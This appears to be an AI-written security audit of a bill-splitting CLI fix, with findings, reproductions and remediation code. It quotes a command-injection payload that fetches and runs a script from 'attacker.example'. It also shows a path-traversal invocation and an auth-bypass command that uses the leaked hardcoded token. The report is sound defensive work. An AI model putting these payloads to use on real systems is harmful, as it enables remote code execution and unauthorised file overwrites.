# Security Report: 001-bill-splitting-errors

## Scope

Baseline commit: `bee28e3` (working tree, with the phase-4 fix applied and uncommitted).

Changed files taken from `fix-summary.md`, each read in full:

- `src/split.ts`
- `src/discount.ts`
- `src/export.ts`

Extended one hop, as the agent brief requires, to the modules that call or guard those files:

- `src/cli.ts` — the only caller of all three changed modules; parses every user-controlled flag
- `src/auth.ts` — the authorisation guard on the `export` command, and therefore on `src/export.ts`
- `src/money.ts` — called by `cli.ts` to produce the `totalCents` value fed into `split.ts`
- `src/index.ts` — process entry point
- `package.json` — dependency surface

### Resolved by this fix, and worth stating plainly

Change 3 removed a **CRITICAL command injection**. The pre-fix `src/export.ts` built a shell
string, `execSync(\`echo ${body} > ${target}\`)`, from two unvalidated user inputs, so
`--body "x; curl attacker.example/s.sh | sh"` executed arbitrary commands as the invoking user.
The replacement uses `fs.writeFileSync` and no longer touches a shell. A grep of `src/` for
`child_process`, `execSync`, `spawn`, `eval`, and `Function(` now returns no matches. This is the
single largest security improvement in the change set, and none of the findings below is close to
it in severity.

## Findings

### HIGH: Admin token hardcoded in source and committed to git

- Location: `src/auth.ts:5`
- Category: hardcoded secret
- Description: The token that authorises the privileged `export` command is a string literal in
  the source tree: `const ADMIN_TOKEN = 'hw4-admin-2f9c1e77';`. It is the *only* guard on
  `runExport` (`src/cli.ts:54`), and therefore the only thing standing between an arbitrary user
  and the file-writing code path that phase 4 modified. It is committed — `git log` shows it
  present since `285cc22`, so rotating the constant does not remove it from history. Because
  `package.json` declares `bin.receipt-split` → `dist/index.js`, the token also ships inside any
  compiled artifact distributed to users.
- Attack scenario: An attacker reads the token from any source they can reach — the repository, a
  fork, CI logs, or `strings dist/index.js` on an installed copy of the package. They then run:

  ```
  receipt-split export --title receipt --body "anything" --out /tmp --token hw4-admin-2f9c1e77
  ```

  The `isAdmin` check passes and the privileged path executes. Verified: the manual-verification
  section of `fix-summary.md` itself contains a working invocation with the live token, which is a
  good illustration of how readily this secret propagates into other documents.
- Impact: Complete authorisation bypass for the `export` command. Every user of the software
  shares one credential that cannot be revoked, rotated per-user, or audited. Combined with the
  MEDIUM finding below, an attacker who knows the token can write attacker-controlled content to
  paths outside the directory the operator nominated.
- Remediation: Read the secret from the environment, fail closed when it is unset, and compare in
  constant time (this also fixes the LOW finding below). Then rotate the leaked value and purge it
  from `fix-summary.md`.

  ```ts
  import { timingSafeEqual } from 'node:crypto';

  export function isAdmin(token: string | undefined): boolean {
    const expected = process.env.RECEIPT_SPLIT_ADMIN_TOKEN;
    if (!expected || !token) {
      return false;
    }
    const a = Buffer.from(token, 'utf8');
    const b = Buffer.from(expected, 'utf8');
    return a.length === b.length && timingSafeEqual(a, b);
  }
  ```

### MEDIUM: `exportReceipt` does not confine the written file to `outDir`

- Location: `src/export.ts:9` (`path.join(outDir, \`${title}.txt\`)`)
- Category: missing validation
- Description: `title` reaches `path.join` with no check for path separators or `..` segments.
  `path.join` normalises `..` rather than rejecting it, so a title containing `..` walks out of
  `outDir` before the file is written at line 10. The `.txt` suffix is forced, which bounds the
  damage, but it does not bound the *location*. This is a pre-existing weakness that the fix
  carried across intact — the brief asks for exactly this, since a fix can expose a flaw the
  previous code masked. Here the previous code had the same traversal, plus command injection on
  top of it.
- Attack scenario: Confirmed by execution against this working tree, writing only into a
  scratch directory under `%TEMP%`:

  ```
  mkdir %TEMP%\hw4sec\receipts
  npx tsx src/index.ts export --title "../escaped" --body "pwned" \
    --out "%TEMP%\hw4sec\receipts" --token hw4-admin-2f9c1e77
  ```

  Output: `Wrote C:\Users\konst\AppData\Local\Temp\hw4sec\escaped.txt`. The file landed in
  `hw4sec\`, one level above the `receipts\` directory that was passed as `outDir`. A real target
  would be `--title "../../../../Users/victim/Desktop/notes"`, overwriting an existing `notes.txt`
  with attacker content.
- Impact: Overwrite of any `.txt`-suffixed path the process user can write, with fully
  attacker-controlled contents. The realistic severity depends on the caller. Invoked as the CLI,
  the attacker also controls `--out`, so traversal buys them little that `--out` did not already
  give them — hence MEDIUM rather than HIGH. The exposure becomes materially worse for any caller
  that treats `exportReceipt` as a library and supplies a fixed, trusted `outDir` while passing a
  title through from an untrusted source; the function's signature currently implies a containment
  guarantee it does not provide.
- Remediation: Reject separators in the title and verify containment after resolution.

  ```ts
  export function exportReceipt(title: string, body: string, outDir: string): string {
    if (/[\\/]/.test(title) || title === '.' || title === '..') {
      throw new Error('title must not contain a path separator');
    }
    const root = path.resolve(outDir);
    const target = path.resolve(root, `${title}.txt`);
    if (target !== path.join(root, `${title}.txt`) || !target.startsWith(root + path.sep)) {
      throw new Error('resolved path escapes the output directory');
    }
    fs.writeFileSync(target, `${body}\n`);
    return target;
  }
  ```

### LOW: Admin token compared with `===`, which is not constant time

- Location: `src/auth.ts:11`
- Category: insecure comparison
- Description: `token === ADMIN_TOKEN` short-circuits at the first differing byte and on a length
  mismatch, so comparison time correlates with how much of the guess is correct.
- Attack scenario: The textbook attack is byte-at-a-time recovery: submit `a...`, `b...`, and time
  each response to learn the first character, then extend. That attack does not work here today.
  Each guess is a separate `node` process, and process startup jitter is on the order of
  milliseconds while the comparison difference is on the order of nanoseconds — several orders of
  magnitude of noise. There is also no in-process attempt loop for an attacker to drive.
- Impact: None directly today. It becomes exploitable the moment `isAdmin` is called from a
  long-lived process, such as an HTTP handler, where per-request timing is measurable.
- Remediation: Use `crypto.timingSafeEqual` on equal-length buffers, as shown in the HIGH finding
  above. Note that `timingSafeEqual` throws on length mismatch, so the length check must come
  first and will itself leak length — acceptable for a fixed-length token.

### LOW: `splitEvenly` allocates an unbounded array, and the fix doubled its peak memory

- Location: `src/split.ts:12-14`
- Category: missing validation
- Description: `people` is validated for integrality and positivity at `src/split.ts:6` but has no
  upper bound, so it sizes an allocation directly. Change 1 appended `.map()` to the existing
  `.fill()`, and `.map()` builds a second array of the same length while the first is still live,
  so peak memory is now roughly twice the pre-fix figure for the same input. This is a small
  regression introduced by the fix, not a pre-existing issue.
- Attack scenario: Measured on this tree —
  `npx tsx -e "import {splitEvenly} from './src/split'; splitEvenly(1000, 20000000)"` consumed
  **304 MB** of heap for 20 million people, about 15 bytes per element, consistent with two live
  arrays. Extrapolating, `receipt-split split --total 10 --people 100000000` requires roughly
  1.5 GB and exceeds V8's default old-space limit, crashing the process with an out-of-memory
  abort.
- Impact: Denial of service. For the CLI this is self-inflicted — the attacker crashes their own
  process — which is why it is LOW. It matters if `splitEvenly` is ever exposed behind a service,
  where an unbounded `people` becomes a remote memory-exhaustion primitive.
- Remediation: Bound the input at the validation site that already exists, and avoid the second
  allocation.

  ```ts
  const MAX_PEOPLE = 10_000;
  if (!Number.isInteger(people) || people < 1 || people > MAX_PEOPLE) {
    throw new Error(`people must be an integer between 1 and ${MAX_PEOPLE}`);
  }

  const base = Math.floor(totalCents / people);
  const remainder = totalCents - base * people;
  return Array.from({ length: people }, (_, index) =>
    index < remainder ? base + 1 : base
  );
  ```

### LOW: `tipPercent` is unvalidated, reintroducing the exact defect the discount clamp fixed

- Location: `src/discount.ts:10-12`, reached from `src/cli.ts:35`
- Category: missing validation
- Description: Change 2 clamped `percentOff` to `[0, 100]` in `applyDiscount`, but `addTip` on the
  adjacent lines received no equivalent treatment, and neither does `cli.ts` validate the parsed
  number. `Number()` in `src/cli.ts:35` converts non-numeric input to `NaN` and passes it straight
  through. The fix is therefore incomplete with respect to its own stated goal of preventing
  nonsensical totals — a negative tip is arithmetically identical to an unclamped discount.
- Attack scenario: Two confirmed runs against this tree:

  ```
  npx tsx src/index.ts split --total 20.00 --people 2 --tip -150
  ```

  prints `Total: -$10.00` and `Per person (2): -$5.00` — a negative bill, which is precisely the
  outcome `--discount 150` was clamped to prevent (that case now correctly prints `Total: $0.00`).

  ```
  npx tsx src/index.ts split --total 20.00 --people 2 --tip abc
  ```

  prints `Total: $NaN` and `Shares sum to: $NaN`, with no error and exit code 0.
- Impact: Integrity of financial output, not a memory-safety or access-control issue. A caller who
  trusts the exit code gets a silently wrong or negative figure. There is no attacker gain beyond
  producing bad records, so this is LOW; it is reported because it is a direct gap in the change
  under review rather than an unrelated observation.
- Remediation: Clamp and validate symmetrically with the discount path.

  ```ts
  export function addTip(amountCents: number, tipPercent: number): number {
    if (!Number.isFinite(tipPercent)) {
      throw new Error('tipPercent must be a finite number');
    }
    const clampedTipPercent = Math.min(100, Math.max(0, tipPercent));
    return amountCents + Math.round(amountCents * (clampedTipPercent / 100));
  }
  ```

### INFO: Dev-only dependency advisories via the jest toolchain

- Location: `package.json:20-27`
- Category: dependency
- Description: `npm audit --omit=dev` reports **0 vulnerabilities** — the application ships no
  runtime dependencies at all, and every changed file imports only Node builtins (`node:fs`,
  `node:path`). The full `npm audit` reports 21 high-severity entries, all of which resolve to a
  single advisory, GHSA-mh99-v99m-4gvg in `brace-expansion` (DoS via unbounded expansion), reached
  transitively through `minimatch` → `glob` → `jest` / `ts-jest`.
- Impact: None in production. The exposure is limited to developer machines and CI runners
  processing hostile glob patterns, which is not a path any untrusted input reaches here.
- Remediation: No action required for this fix. If you want the audit clean, add an `overrides`
  entry pinning `brace-expansion` to a patched release rather than running `npm audit fix --force`,
  which the tool warns would downgrade `ts-jest` to 27.0.3 and break the test suite.

## Checks Performed

| Category | Result |
|---|---|
| Injection (command / shell) | Clear — the fix removed the only `execSync` call; no `child_process`, `spawn`, `eval`, or `Function()` remains anywhere in `src/` |
| Injection (path construction) | 1 finding — MEDIUM, `src/export.ts:9` |
| Injection (template / SQL) | Not applicable — no templating engine and no database in the project |
| Hardcoded secrets | 1 finding — HIGH, `src/auth.ts:5` |
| Insecure comparison | 1 finding — LOW, `src/auth.ts:11` |
| Missing validation | 2 findings — LOW `src/split.ts:12-14`, LOW `src/discount.ts:10-12` |
| Unsafe dependencies | 1 finding — INFO, dev-only; 0 runtime vulnerabilities |
| XSS | Not applicable — the program renders no HTML; output goes to stdout via `console.log` at `src/index.ts:5` |
| CSRF | Not applicable — no HTTP server, no session, no request handling anywhere in the project |
| Authorisation coverage | Checked — `export` is guarded at `src/cli.ts:54`; `split` is unguarded by design and performs no privileged operation |

## Summary

Counts by severity: **0 CRITICAL, 1 HIGH, 1 MEDIUM, 3 LOW, 1 INFO.**

The fix is a clear net security improvement and introduced no new vulnerability of consequence:
it eliminated a CRITICAL command injection in `src/export.ts`, and its one regression is a
doubling of peak memory in `splitEvenly` that only matters at absurd inputs. Nothing in the three
changed files blocks shipping on its own.

The HIGH finding is not in the changed files but guards one of them, and it is the reason this
review does not return a clean verdict: a hardcoded, git-committed, non-rotatable shared token is
the sole authorisation control on the privileged path, and it chains with the MEDIUM path-
containment gap into attacker-controlled writes outside the nominated directory.

**Verdict: safe to ship the bug fix itself; not safe to ship the `export` command until the
hardcoded token in `src/auth.ts:5` is moved to configuration and rotated.**

## References

Every file and line inspected:

- `src/split.ts:1-19` — full file; `:5-8` validation guard, `:10-14` changed lines, `:17-19` `sumShares`
- `src/discount.ts:1-21` — full file; `:5-8` changed lines, `:10-12` `addTip`, `:14-21` `computeTotalCents`
- `src/export.ts:1-12` — full file; `:5-6` imports, `:8-12` changed function body
- `src/cli.ts:1-74` — full file; `:20-30` `parseFlags`, `:32-51` `runSplit`, `:53-60` `runExport`, `:54` authorisation guard, `:62-74` `runCli` dispatch
- `src/auth.ts:1-12` — full file; `:5` hardcoded token, `:7-12` `isAdmin`
- `src/money.ts:1-18` — full file; `:6-12` `parseAmountToCents`, `:14-18` `formatCents`
- `src/index.ts:1-6` — full file; entry point and exit code handling
- `package.json:1-35` — dependency and script surface; `:7-9` `bin` mapping, `:20-27` devDependencies
- `context/bugs/001-bill-splitting-errors/fix-summary.md:1-127` — scope, and the leaked token at `:120`

Commands run during review:

- `git rev-parse --short HEAD` → `bee28e3`
- `git diff --stat src` → 3 files, 9 insertions, 5 deletions
- `git log --oneline -5 -- src/auth.ts` → token present since `285cc22`
- `git grep -n "hw4-admin-2f9c1e77"` → `src/auth.ts:5`
- `npm audit --omit=dev` → 0 vulnerabilities; `npm audit` → 21 high, all `brace-expansion`
- CLI reproductions of the path escape, the negative and `NaN` tip cases, and the 20M-element
  heap measurement, as quoted in the findings above
